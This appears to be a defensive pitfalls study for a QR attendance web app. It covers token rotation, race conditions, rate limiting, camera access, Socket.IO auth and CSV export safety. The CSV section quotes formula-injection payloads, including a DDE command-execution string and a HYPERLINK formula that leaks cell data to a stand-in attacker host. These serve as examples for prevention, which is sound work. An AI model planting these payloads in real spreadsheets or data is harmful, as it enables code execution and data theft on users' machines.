# Pitfalls Research

**Domain:** QR-Based Smart Attendance System (Express v5 + TypeScript NodeNext ESM + Mongoose v9 + Socket.IO v4 + React 19 / Vite 8)
**Researched:** 2026-12-25
**Confidence:** MEDIUM (verified across official migration docs, OWASP guidance, and direct codebase inspection; some runtime behaviors for pre-release/newest majors like TypeScript 7 / Zod 4 / Mongoose 9 should be verified during Phase 1–2 implementation)

---

## Critical Pitfalls

### Pitfall 1: Rotating QR Grace-Window Miscalibration (False Rejections vs. Screenshot Replay)

**What goes wrong:**
Either the backend rejects every previous QR token the instant a new one rotates (zero grace window), causing legitimate students in a lecture hall to fail when their camera takes 1.5s to focus or campus Wi-Fi stalls; OR the backend accepts tokens for 30–60+ seconds (or relies on predictable/unsigned payloads like `{ sessionId, timestamp }`), allowing absent students to check in from screenshots forwarded in group chats.

**Why it happens:**
Developers either implement naive exact-match current-token checks (`token === session.currentToken`) without accounting for network/autofocus latency, or widen JWT/token `expiresIn` to mask latency instead of using a bounded sliding rotation window. Storing rotation timers only in the teacher's browser also lets a client clock drift or pause.

**How to avoid:**
- **Server-authoritative rotation:** Drive token rotation on the server (5–10s rotation cadence) using HMAC-SHA256 or short-lived signed tokens encoding `{ sessionId, step/nonce, exp }`, or store a rolling 2-slot buffer (`currentToken` + `previousToken`).
- **Tight bounded grace window:** Accept only token $N$ and immediately preceding token $N-1$ within a strict **2–5 second** grace window (total effective window ~10–15s), never an arbitrary long TTL.
- **Immediate kill on close:** Reject all tokens—including those still inside their grace window—the instant `session.status !== "active"` (closed or expired session).
- **QR rendering hygiene:** Always render QR codes with dark modules on a light background with a full 4-module quiet zone; inverted dark-mode QR codes fail on many mobile camera decoders under projector glare.

**Warning signs:**
- Students report intermittent `400/410 Token Expired` errors right as the QR flips on the projector.
- Absent students successfully mark attendance using a screenshot sent >15 seconds earlier.
- Token validation passes after the teacher clicks "End Session".

**Phase to address:**
Phase handling Attendance Session Lifecycle & Dynamic QR Generation.

---

### Pitfall 2: Duplicate Scan Race Conditions & Unhandled `E11000` Crashes

**What goes wrong:**
Under real classroom load, a single student submits multiple concurrent `POST /api/attendance/scan` requests—either because browser QR libraries (`html5-qrcode`, `jsQR` in `requestAnimationFrame`) decode 10–30 frames per second before React state disables scanning, or because spotty classroom Wi-Fi triggers retries/double-taps. If the backend uses a check-then-insert pattern (`await Attendance.findOne(...)` then `await Attendance.create(...)`), both concurrent requests pass the `findOne` check and either insert duplicate attendance rows or crash with an unhandled MongoDB `E11000 duplicate key error` (`500 Internal Server Error`).

**Why it happens:**
Check-then-insert is not atomic across concurrent async ticks, and React `useState` updates are asynchronous—a `requestAnimationFrame` callback keeps firing across frames between `decode()` and the next render.

**How to avoid:**
- **Database-level atomic guard:** Enforce a unique compound index on `Attendance`: `schema.index({ sessionId: 1, studentId: 1 }, { unique: true })`. Ensure neither `sessionId` nor `studentId` can ever be `null`/`undefined` (MongoDB treats `null` as a value in unique compound indexes and rejects a second `null` entry).
- **Explicit `E11000` handling:** Catch `error.code === 11000` in the scan controller/service and return a clean `409 Conflict` (or idempotent `200` "Already checked in") instead of leaking a `500`.
- **Synchronous frontend scan lock:** Guard the decoder callback with a synchronous mutable ref (`isSubmittingRef.current = true`) before issuing `fetch()`, releasing it only on retryable errors—never rely solely on `useState` to pause scanning.
- **Production index hygiene:** Set `autoIndex: process.env.NODE_ENV !== "production"` on Mongoose and run explicit index sync/migrations during deploy so multiple instances don't lock collections on startup.

**Warning signs:**
- Two attendance documents exist for the same `(sessionId, studentId)` pair.
- Backend logs show `MongoServerError: E11000 duplicate key error` returning `500` to students.
- Network tab shows 3–15 rapid `POST /api/attendance/scan` calls per single scan.

**Phase to address:**
Database Schema Design phase (index definition) and Student QR Scanning & Deduplication phase (controller + frontend lock).

---

### Pitfall 3: Campus NAT IP Rate-Limiting Locking Out an Entire Classroom

**What goes wrong:**
`express-rate-limit` is mounted on `/api/auth/login` or `/api/attendance/scan` using its default `ip` key generator with a tight limit (e.g., 10–20 requests/minute). In a real university lecture hall, 80–200 students connected to campus Wi-Fi often exit through **a single shared NAT gateway IP**. When class starts and everyone logs in or scans within 30 seconds, 90% of legitimate students get hit with `429 Too Many Requests`.

**Why it happens:**
Developers test rate limiting from `localhost` (1 user = 1 IP) and forget that classrooms concentrate dozens of simultaneous users behind one campus NAT IP—or forget `app.set("trust proxy", 1)` behind a reverse proxy, causing *all* users worldwide to share `req.ip === "127.0.0.1"`.

**How to avoid:**
- **Separate key strategies by endpoint:**
  - On authenticated scan endpoints (`POST /api/attendance/scan`), rate-limit by **authenticated `userId`** (`keyGenerator: (req) => req.user?.id ?? ipKeyGenerator(req.ip)`), not IP alone, because a single student only needs 1–3 scan attempts per minute.
  - On unauthenticated auth endpoints (`/api/auth/login`, `/api/auth/register`), key by `ip + normalizedEmail` (or allow higher IP burst headroom with tight per-account throttling) so 150 students on campus Wi-Fi can log in simultaneously without blocking each other while still stopping credential stuffing against one account.
- **Configure proxy trust intentionally:** Set `app.set("trust proxy", 1)` only when deployed behind a single known reverse proxy (Render/Railway/Nginx) so `req.ip` reflects `X-Forwarded-For` accurately.

**Warning signs:**
- Multiple students in the same room simultaneously receive `429 Too Many Requests` on first scan/login attempt.
- In production behind a proxy, `req.ip` logs as `127.0.0.1` or the load balancer's private IP for every request.

**Phase to address:**
Phase configuring Security Middleware & Auth, and Attendance Scan Endpoint phase.

---

### Pitfall 4: Browser `getUserMedia` Blocked on Mobile LAN & iOS Safari Camera Quirks

**What goes wrong:**
The student QR scanner works on `http://localhost:5173` on a laptop, so testing stops there. When opened on a phone over local Wi-Fi (`http://192.168.x.x:5173`), `navigator.mediaDevices` is `undefined` because browsers restrict camera access to **Secure Contexts** (`https://` or `localhost`). Furthermore, on iOS Safari:
1. Omitting `playsInline`, `muted`, and `autoPlay` on `<video>` forces native fullscreen or shows a black frame.
2. Using `facingMode: { exact: "environment" }` throws `OverconstrainedError` on laptops, desktops, and older tablets without a rear camera.
3. React 19 `StrictMode` double-mounts `useEffect` in development; if `getUserMedia` resolves after unmount or cleanup fails to call `track.stop()`, the camera hardware stays locked and throws `NotReadableError` on the second mount.

**Why it happens:**
Desktop `localhost` bypasses HTTPS restrictions, masking mobile secure-context failures until live demo day; React `StrictMode` async race conditions aren't obvious if cleanup only checks a synchronous ref.

**How to avoid:**
- **HTTPS everywhere (including mobile dev):** Use a local SSL plugin (e.g., `@vitejs/plugin-basic-ssl` or `mkcert`) when testing on phones over LAN, and require HTTPS in production.
- **iOS-safe video attributes:** Always render `<video playsInline muted autoPlay />` and call `await videoEl.play()` after assigning `srcObject`.
- **Graceful constraints:** Request `{ video: { facingMode: { ideal: "environment" } } }` (never `exact`).
- **Cancellation-safe cleanup:** Track `let cancelled = false` inside `useEffect`; if `getUserMedia` resolves after `cancelled === true`, immediately call `stream.getTracks().forEach(t => t.stop())`. Also handle `NotAllowedError` with clear instructions to re-enable camera access in Safari/Chrome site settings (since iOS does not re-prompt after "Don't Allow").

**Warning signs:**
- `Cannot read properties of undefined (reading 'getUserMedia')` on mobile devices.
- Black video box or native fullscreen player popping up on iPhones.
- Camera LED stays on after navigating away from the `/scan` route.

**Phase to address:**
Dev Environment Setup (HTTPS/proxy) and Student QR Scanner Frontend phase.

---

### Pitfall 5: ESM Static Import Hoisting Evaluating `process.env` Before `dotenv.config()` (Active Codebase Bug)

**What goes wrong:**
In `backend/package.json` (`"type": "module"`), ESM static `import` statements are hoisted and evaluated depth-first before the importing module's body executes. Currently, `backend/src/app.ts` reads `process.env.CLIENT_URL` at top-level module load (`cors({ origin: process.env.CLIENT_URL, credentials: true })`). Calling `dotenv.config()` *after* `import app from "./app.js"` in `backend/src/server.ts` leaves `process.env.CLIENT_URL` as `undefined`, silently disabling strict CORS origin matching or breaking `credentials: true` browser requests.

**Why it happens:**
CommonJS developers expect `require("dotenv").config(); const app = require("./app");` to execute top-to-bottom. In ESM, `import app from "./app.js"` executes **before** `dotenv.config()` even if `dotenv.config()` appears on line 2!

**How to avoid:**
- **Side-effect import first:** Put `import "dotenv/config";` as line 1 of `backend/src/server.ts` (before `./app.js` and before any DB/config import).
- **Centralized Zod env validation:** Create `backend/src/config/env.ts` that parses `process.env` with `zod` (`CLIENT_URL`, `MONGO_URI`, `JWT_SECRET`, `PORT`) and fails fast on startup if any required key is missing. Import `env` from `./config/env.js` instead of scattering raw `process.env.*` reads.

**Warning signs:**
- `process.env.CLIENT_URL` or `process.env.JWT_SECRET` logs as `undefined` inside `app.ts` even though `.env` is populated.
- Browser CORS errors complaining `Access-Control-Allow-Origin` is missing or `*` when `credentials: "include"` is used.

**Phase to address:**
Phase 1 (Server Boot, Env Validation & Health Check).

---

### Pitfall 6: Socket.IO Cookie Auth Failure & Unauthorized Room Snooping

**What goes wrong:**
Three distinct mistakes occur when wiring Socket.IO (`^4.8.4`) with `httpOnly` JWT cookies:
1. Trying to pass the JWT via `socket.handshake.auth.token` from React—impossible when the JWT is properly marked `httpOnly: true` (often tempting developers to drop `httpOnly` or duplicate the token in `localStorage`).
2. Setting `cors: { origin: "*" }` with `credentials: true`, or omitting `withCredentials: true` on `socket.io-client`, causing browsers to drop the cookie on handshake.
3. Allowing any authenticated socket to `socket.emit("join-session", sessionId)` without verifying **role and ownership/enrollment**—letting a student join the teacher's room to intercept live rotating QR tokens or view other students' check-ins.

**Why it happens:**
Socket.IO does not run Express's `cookie-parser` middleware automatically, and Socket.IO room joins (`socket.join(...)`) have no built-in authorization layer.

**How to avoid:**
- **Parse handshake cookies in `io.use()`:** Read `socket.handshake.headers.cookie`, parse it (using `cookie` or a tiny cookie header parser), verify the JWT with `jsonwebtoken`, and reject unauthenticated sockets with `next(new Error("Unauthorized"))`.
- **Explicit CORS + `withCredentials`:** Set Socket.IO `cors: { origin: env.CLIENT_URL, credentials: true }` (never `"*"`) and client `io(url, { withCredentials: true })`. Keep `polling` enabled in `transports` (default `["polling", "websocket"]`) so browser cookies reliably attach on the initial HTTP handshake before upgrading to WebSocket.
- **Verify room authorization & never broadcast QR secrets to students:** Before calling `socket.join(sessionRoom)`, verify `socket.data.user.role === "teacher"` and `session.teacherId.equals(socket.data.user.id)`. Students should NOT receive rotating QR token events over Socket.IO—only the teacher projector view needs live QR rotation and the live check-in feed.

**Warning signs:**
- `socket.handshake.headers.cookie` is `undefined` in `io.use()`.
- `connect_error` fires continuously in browser console with CORS/401 messages.
- Any logged-in student client can listen to `qr:rotate` or `attendance:marked` events for any `sessionId`.

**Phase to address:**
Real-Time Teacher Feed & Socket.IO Integration phase.

---

### Pitfall 7: Express v5, Zod v4, and Strict TypeScript (`NodeNext` / `exactOptionalPropertyTypes`) Surprises

**What goes wrong:**
`backend/package.json` installs major versions (`express ^5.3.0`, `zod ^4.6.7`, `mongoose ^9.13.6`, `typescript ^7.1.2`, `bcryptjs ^3.0.3`), and `backend/tsconfig.json` enables `nodenext`, `verbatimModuleSyntax`, `noUncheckedIndexedAccess`, and `exactOptionalPropertyTypes`. Common traps include:
- **Express v5 `req.query` is read-only:** Validation middleware that writes `req.query = parsed.data` throws a runtime `TypeError` because `req.query` is now a getter.
- **Express v5 `req.body` is `undefined` without body match:** Accessing `req.body.email` on a request missing `Content-Type: application/json` throws `TypeError` (Express v4 defaulted to `{}`).
- **Express v5 `path-to-regexp` v8 startup crashes:** Bare wildcards (`app.all("*", ...)`) throw `PathError` at boot—must be named (`app.all("/*splat", ...)`).
- **Zod v4 API changes:** `required_error`, `invalid_type_error`, and `z.string().nonempty()` are removed/changed in Zod v4; use `{ error: ... }` and `.min(1)`.
- **`exactOptionalPropertyTypes` + Zod `.optional()`:** Zod infers `{ prop?: string | undefined }`, which causes TS errors when spreading into Mongoose or functions expecting omitted keys.
- **Duplicate TS config:** `backend/package.json` currently embeds stale `compilerOptions` and `"exclude": ["tests"]`, while `backend/tsconfig.json` has no `"exclude"`—creating `backend/tests/` will break `npm run build` (`rootDir: "./src"`).

**How to avoid:**
- Store validated inputs on `res.locals.validated` (never mutate `req.query`); always parse `req.body` through Zod (`req.body ?? {}`).
- Remove the duplicate `compilerOptions`/`include`/`exclude` block from `backend/package.json` and add `"exclude": ["node_modules", "dist", "tests"]` to `backend/tsconfig.json`.
- Always import relative files with `.js` extensions and use `import type` for type-only imports (`verbatimModuleSyntax`).
- Add a centralized 4-arg Express v5 error handler `(err, req, res, next)` (no `express-async-errors` wrapper needed—Express v5 natively forwards rejected async promises).

**Warning signs:**
- `TypeError: Cannot set property query of #<IncomingMessage>` from validation middleware.
- `PathError: Missing parameter name` on 404 catch-all route at server startup.
- `tsc` fails with `File '.../tests/...' is not under 'rootDir'` when adding tests.

**Phase to address:**
Phase 1 (TSConfig cleanup, Express error/404 shell, Zod validation middleware).

---

### Pitfall 8: CSV Formula Injection & Broken Excel Encoding in Attendance Exports

**What goes wrong:**
Exported attendance `.csv` files include user-controlled strings (`studentName`, `email`, `courseTitle`). If a student registers their name as `=cmd|'/C calc'!A0` or `=HYPERLINK("https://evil.example?leak="&A1, "Click")`—or even `+1234` / `@mention`—opening the exported file in Microsoft Excel or LibreOffice Calc executes the cell as a spreadsheet formula. Separately, forgetting RFC 4180 quoting breaks columns whenever a name/title contains commas, and omitting UTF-8 BOM corrupts accented/non-Latin names in Windows Excel.

**Why it happens:**
Developers build CSV strings with `rows.map(r => r.join(",")).join("\n")` without escaping quotes/commas or neutralizing formula-triggering leading characters.

**How to avoid:**
- **Formula neutralization:** Before quoting any cell, check if the trimmed/raw string starts with `=`, `+`, `-`, `@`, `\t` (`0x09`), `\r` (`0x0D`), `\n` (`0x0A`), or full-width equivalents (`＝`, `＋`, `－`, `＠`). Prefix dangerous cells with a single quote `'` (e.g., `'=cmd...`).
- **Strict RFC 4180 quoting:** Wrap every cell in double quotes `"..."` and escape internal double quotes as `""` so attackers cannot inject `",=cmd...` to break into a new column.
- **Excel compatibility & headers:** Prepend UTF-8 BOM (`\uFEFF`) and serve with `Content-Type: text/csv; charset=utf-8` and `Content-Disposition: attachment; filename="attendance-<safe-slug>.csv"` (sanitizing filename against header injection).

**Warning signs:**
- CSV export uses naive `.join(",")` without quoting.
- Registering a student named `=1+1` results in `2` when opened in Excel.

**Phase to address:**
Reporting & CSV Export phase.

---

## Technical Debt Patterns

| Shortcut | Immediate Benefit | Long-term Cost | When Acceptable |
|----------|-------------------|----------------|-----------------|
| Storing JWT in `localStorage` instead of `httpOnly` cookie | Avoids CORS `credentials: true` & Socket.IO cookie parsing | Exposes auth & teacher session tokens to any XSS vulnerability | **Never** (project explicitly mandates HTTP-only JWT cookies) |
| Keeping `compilerOptions` inside both `backend/package.json` and `backend/tsconfig.json` | None (accidental leftover) | Confuses tooling; `tests/` breaks `tsc` build when added | **Never** — clean up in Phase 1 |
| Leaving `autoIndex: true` enabled in production Mongoose | Zero manual migration step | Startup index-build locks & crashes across multi-instance deployments | Acceptable only in local dev (`NODE_ENV !== "production"`) |
| Trusting client-supplied `studentId` or `timestamp` in scan payload | Simpler API payload | Trivial proxy attendance & spoofed timestamps via cURL/Postman | **Never** — derive `studentId` from verified JWT & `markedAt` from server clock |
| Scanning QR code without enrollment check (`Course` membership) | Fewer DB queries on scan | Any logged-in student on campus can mark attendance in courses they aren't enrolled in | **Never** |
| Using in-memory `Map` for Socket.IO rooms / rate limits | Zero Redis dependency for single-node v1 | Breaks horizontal scaling if deployed across >1 Node process/worker | Acceptable in v1 single-process MVP if documented as a scaling boundary |

---

## Integration Gotchas

| Integration | Common Mistake | Correct Approach |
|-------------|----------------|------------------|
| **Vite `/api` proxy + Cookies** | Hardcoding `http://localhost:5000` in frontend `fetch()` triggers cross-origin `SameSite` cookie headaches in dev; omitting `ws: true` breaks Socket.IO | Proxy `/api` and `/socket.io` (with `ws: true`) in `frontend/vite.config.ts`, and use relative `/api/...` URLs with `credentials: "include"` |
| **HTTP-only Cookies across Dev vs. Prod** | Setting `secure: true` unconditionally breaks login on `http://localhost`; setting `sameSite: "none"` without `secure: true` is rejected by modern browsers | Set `secure: env.NODE_ENV === "production"`, `httpOnly: true`, and `sameSite: isCrossOriginProd ? "none" : "lax"` (best: serve frontend + `/api` under same site so `sameSite: "lax"` works everywhere) |
| **Mongoose v9 + ESM `NodeNext`** | Passing unvalidated `req.body` or `exactOptionalPropertyTypes` `{ prop: undefined }` into Mongoose `.create()`, or forgetting `.lean()` on read-only queries | Parse inputs with Zod v4 first, strip `undefined` keys if needed, and use `.lean()` for list/export/stats endpoints |
| **Socket.IO + Express HTTP Server** | Calling `app.listen(PORT)` in `server.ts` while attaching Socket.IO to a separate `http.createServer(app)` causes `/socket.io` 404s | Create one `const httpServer = createServer(app)`, attach `new Server(httpServer, ...)`, and call `httpServer.listen(PORT)` |
| **`bcryptjs` v3 + `@types/bcryptjs` v2** | Assuming `@types/bcryptjs` v2.4.6 matches `bcryptjs` v3.0.3 ESM exports without checking `tsc` under `verbatimModuleSyntax` | Test `import bcrypt from "bcryptjs"` under `npm run type-check` in Auth phase; drop stale `@types/bcryptjs` if `bcryptjs` v3 ships accurate built-in types |

---

## Performance Traps

| Trap | Symptoms | Prevention | When It Breaks |
|------|----------|------------|----------------|
| **Unthrottled `requestAnimationFrame` QR decoding** | Mobile phone heats up, battery drains, UI lags, and duplicate scan requests fire | Throttle decode loop (e.g., every 150–250ms instead of 60fps), downscale canvas frame, and lock synchronously on first valid scan | Immediately on older/mid-range Android & iOS phones |
| **Broadcasting full roster on every Socket.IO check-in** | Bandwidth spikes and teacher React table re-renders entire DOM 150 times in 30s | Emit lightweight delta events (`attendance:checked_in` with single student summary) scoped to `session:<id>` room | ~100+ students scanning concurrently in a lecture hall |
| **Thundering-herd login/scan on session open** | `bcryptjs` (sync/high cost) or unindexed DB lookups spike CPU/event loop when 200 students hit `/scan` together | Use async `bcrypt.hash` / `bcrypt.compare` with reasonable cost factor (`10`), index `{ courseId, studentId }` and `{ sessionId, studentId }`, and use `.lean()` | ~150–300 simultaneous classroom requests |
| **Unbounded CSV export in memory** | Node memory spikes when exporting a full semester across large courses | Paginate/filter exports by course or date range and stream/cursor Mongoose queries (`Model.find(...).cursor()`) if row counts grow | ~10,000+ attendance records in a single export |

---

## Security Mistakes

| Mistake | Risk | Prevention |
|---------|------|------------|
| **IDOR on Teacher Session / Export Routes** | Teacher B can open, close, view live feed, or export CSV for Teacher A's course/session just by guessing `sessionId`/`courseId` | Enforce ownership (`course.teacherId.equals(req.user.id)`) on every teacher mutation, Socket.IO room join, and CSV export |
| **Missing Enrollment Verification on Scan** | Any authenticated student can scan a friend's classroom QR and pollute attendance records for courses they aren't enrolled in | Verify `(courseId, studentId)` enrollment inside the scan handler *before* recording attendance |
| **Predictable / Unsigned QR Payloads** | QR encodes raw `sessionId` or `sessionId:timestamp`, allowing students to forge future tokens without ever seeing the projector | Sign every QR payload server-side with HMAC-SHA256 (or random CSPRNG nonce mapped server-side to `{ sessionId, expiresAt }`) |
| **Brute-Forcing Course Join Codes** | Short 4-digit join codes can be enumerated to join private courses | Use >=6–8 uppercase alphanumeric CSPRNG characters (`crypto.randomBytes`) + rate limit `/api/courses/join` per user |
| **Missing `express.json({ limit })` & Auth Cookie Clearing** | Large JSON payloads exhaust memory; logout forgets matching cookie `path`/`sameSite`/`secure` options so the browser keeps the cookie | Set `express.json({ limit: "16kb" })`; pass identical cookie attributes (`httpOnly`, `sameSite`, `secure`, `path`) to `res.clearCookie(...)` |

---

## UX Pitfalls

| Pitfall | User Impact | Better Approach |
|---------|-------------|-----------------|
| **Ambiguous scan feedback ("Error" toast)** | Student doesn't know if they were marked present, already scanned, or hit an expired QR—so they keep re-scanning and flooding the server | Show distinct, full-screen state feedback: Green ("Marked Present at HH:MM"), Blue/Amber ("Already Checked In"), Red ("QR Expired — Point camera at screen for next code"), and pause/reset cleanly |
| **No teacher "manual override / late mark" or session auto-expiry** | A student whose phone camera breaks or battery dies has no recourse, or a forgotten session stays open for days | Allow teacher to close session manually + set a max session duration (`expiresAt`), and optionally let teacher manually mark/adjust a student inside the live session |
| **QR code too small / low contrast on classroom projector** | Back-row students cannot focus on the QR code | Render large high-contrast black-on-white QR (`errorCorrectionLevel: "M"`, generous white margin/quiet zone), plus a projector/fullscreen toggle on the teacher session screen |
| **Silent Socket.IO disconnect on teacher screen** | Teacher thinks no students are scanning when Wi-Fi actually dropped the WebSocket | Display connection status badge ("Live" / "Reconnecting...") and refetch current session summary on socket `reconnect` |

---

## "Looks Done But Isn't" Checklist

- [ ] **Server Entrypoint & Env:** Often left with `dotenv` loaded after `app` import — verify `npm run dev` binds port 5000, `CLIENT_URL` is defined inside `app.ts` at startup, and missing `.env` keys fail fast with a clear Zod error.
- [ ] **TypeScript Build Parity:** Often passes `tsx watch` while `npm run build` fails — verify `npm run type-check` and `npm run build` pass with zero errors and `backend/dist/` stays in sync with `backend/src/`.
- [ ] **Auth Cookies & CORS:** Often works in Postman/cURL while failing in browsers — verify `Set-Cookie` has `HttpOnly` + `SameSite`, browser `fetch(..., { credentials: "include" })` persists session across reload, and `logout` actually clears the cookie.
- [ ] **Rotating QR Lifecycle:** Often tested only with one static scan — verify scanning token $N$ succeeds, scanning token $N-1$ within grace window succeeds, scanning token $N-2$ or after session close returns `400/410`, and scanning twice returns `409`/idempotent message without duplicate DB records.
- [ ] **Mobile Camera Scanning:** Often tested only on desktop webcam — verify on a real phone (including iOS Safari over HTTPS) that rear camera opens inline (`playsInline`), permissions denial shows recovery guidance, and navigating away turns off the camera indicator.
- [ ] **Socket.IO Authorization:** Often tested with a single happy-path teacher tab — verify an unauthenticated socket is rejected, a student socket cannot join a teacher session room, and reconnects reconcile missed check-ins.
- [ ] **CSV Export Safety:** Often tested only with clean ASCII names — verify names containing `,`, `"`, and leading `=cmd|...` export with valid column alignment and neutralized `'=` prefix.

---

## Recovery Strategies

| Pitfall | Recovery Cost | Recovery Steps |
|---------|---------------|----------------|
| **Duplicate attendance records created before unique index existed** | MEDIUM | Run a MongoDB aggregation pipeline grouping by `(sessionId, studentId)`, keep the earliest `createdAt` document, delete duplicates, then create `{ sessionId: 1, studentId: 1 }, { unique: true }` |
| **Grace window too tight/wide discovered in live class** | LOW | Move rotation interval & grace window duration into validated env/config constants (`QR_ROTATION_MS`, `QR_GRACE_MS`) so tuning requires only an env update and restart |
| **Campus NAT IP rate limit blocks students mid-lecture** | LOW | Switch scan rate-limiter `keyGenerator` from IP to `req.user.id` and temporarily raise auth IP burst limit + verify `trust proxy` setting |
| **CSV injection vulnerability reported in exports** | LOW | Deploy formula-neutralizing CSV serializer helper (`'=` prefix + RFC 4180 quoting) across all CSV export endpoints; no DB migration needed |
| **Token secret leaked or weak QR signing** | LOW | Rotate `QR_HMAC_SECRET` / `JWT_SECRET` in `.env` (invalidates active short-lived QR tokens immediately and forces fresh login) |

---

## Pitfall-to-Phase Mapping

| Pitfall | Prevention Phase | Verification |
|---------|------------------|--------------|
| ESM `dotenv` hoisting & `tsconfig.json` vs `package.json` conflict | **Phase 1: Foundation & Health Check** | Server boots via `npm run dev` & `npm start`, `env.ts` validates vars before `app` init, `npm run build` + `type-check` pass cleanly |
| Express v5 (`req.query` read-only, `req.body` undefined, named wildcards) & Zod v4 syntax | **Phase 1–2: Core Middleware & Auth** | Validation middleware writes to `res.locals`, global error & 404 handlers return structured JSON, `node:test` integration tests pass |
| Campus NAT IP rate-limiting & Cookie `HttpOnly`/`SameSite` flags | **Phase 2: Authentication & RBAC** | Auth endpoints tested with cookie persistence + `logout` clearance; rate limits keyed safely without blocking shared campus NAT |
| Join-code brute force & teacher IDOR | **Phase 3: Course Management & Enrollment** | Integration tests confirm non-owner teacher gets `403` and CSPRNG join codes enforce rate limits |
| Rotating QR grace window, server-side clock, & anti-proxy validation | **Phase 4: Live Sessions & Rotating QR** | Automated tests verify token $N$ accepted, $N-1$ accepted only inside grace window, expired/closed session rejected, enrollment enforced |
| Duplicate scan race conditions & `E11000` / `autoIndex` | **Phase 4–5: Attendance Marking & Deduplication** | `Promise.all` concurrent scan test with 10 parallel requests creates exactly 1 DB document and returns clean `409`/idempotent response |
| Mobile `getUserMedia` HTTPS, iOS `playsInline`, `StrictMode` cleanup, scan lock | **Phase 5: Student QR Scanner UI** | Manual + component check verifies `playsInline`/`muted`/`autoPlay`, `ideal` facingMode, track `.stop()` on unmount, and ref lock |
| Socket.IO `httpOnly` cookie handshake, CORS, & room ownership | **Phase 6: Real-Time Feed & Analytics** | Test confirms unauthenticated socket rejected, student socket denied teacher room, teacher sees live delta updates & recovers on reconnect |
| CSV formula injection & Excel UTF-8 BOM/quoting | **Phase 6: Reporting & CSV Export** | Unit test verifies `=`, `+`, `-`, `@`, `\t`, `\r`, commas, and quotes are neutralized and RFC 4180 escaped |

---

## Sources

- Codebase inspection: `backend/src/app.ts`, `backend/src/server.ts`, `backend/package.json`, `backend/tsconfig.json`, `frontend/vite.config.ts`, `.planning/codebase/CONCERNS.md` (verified directly)
- Express v5 migration & breaking changes (`req.query` getter, `req.body` undefined, native async error forwarding, `path-to-regexp` v8) — verified via Express migration documentation
- Socket.IO cookie handshake (`socket.handshake.headers.cookie`, CORS `credentials: true`, client `withCredentials: true`) — verified via Socket.IO authentication & CORS docs
- OWASP CSV Injection (Formula Injection) prevention guidance (`=`, `+`, `-`, `@`, `\t`, `\r`, full-width characters, RFC 4180 quoting) — verified via OWASP WSTG
- MongoDB/Mongoose unique compound index concurrency (`E11000`, `null` trap, `autoIndex` in production) — verified via MongoDB/Mongoose indexing docs
- Browser `getUserMedia` Secure Context & iOS Safari `<video playsInline muted autoPlay>` requirements — verified via MDN/WebRTC & React cleanup patterns

---
*Pitfalls research for: QR-Based Smart Attendance System*
*Researched: 2026-12-25*
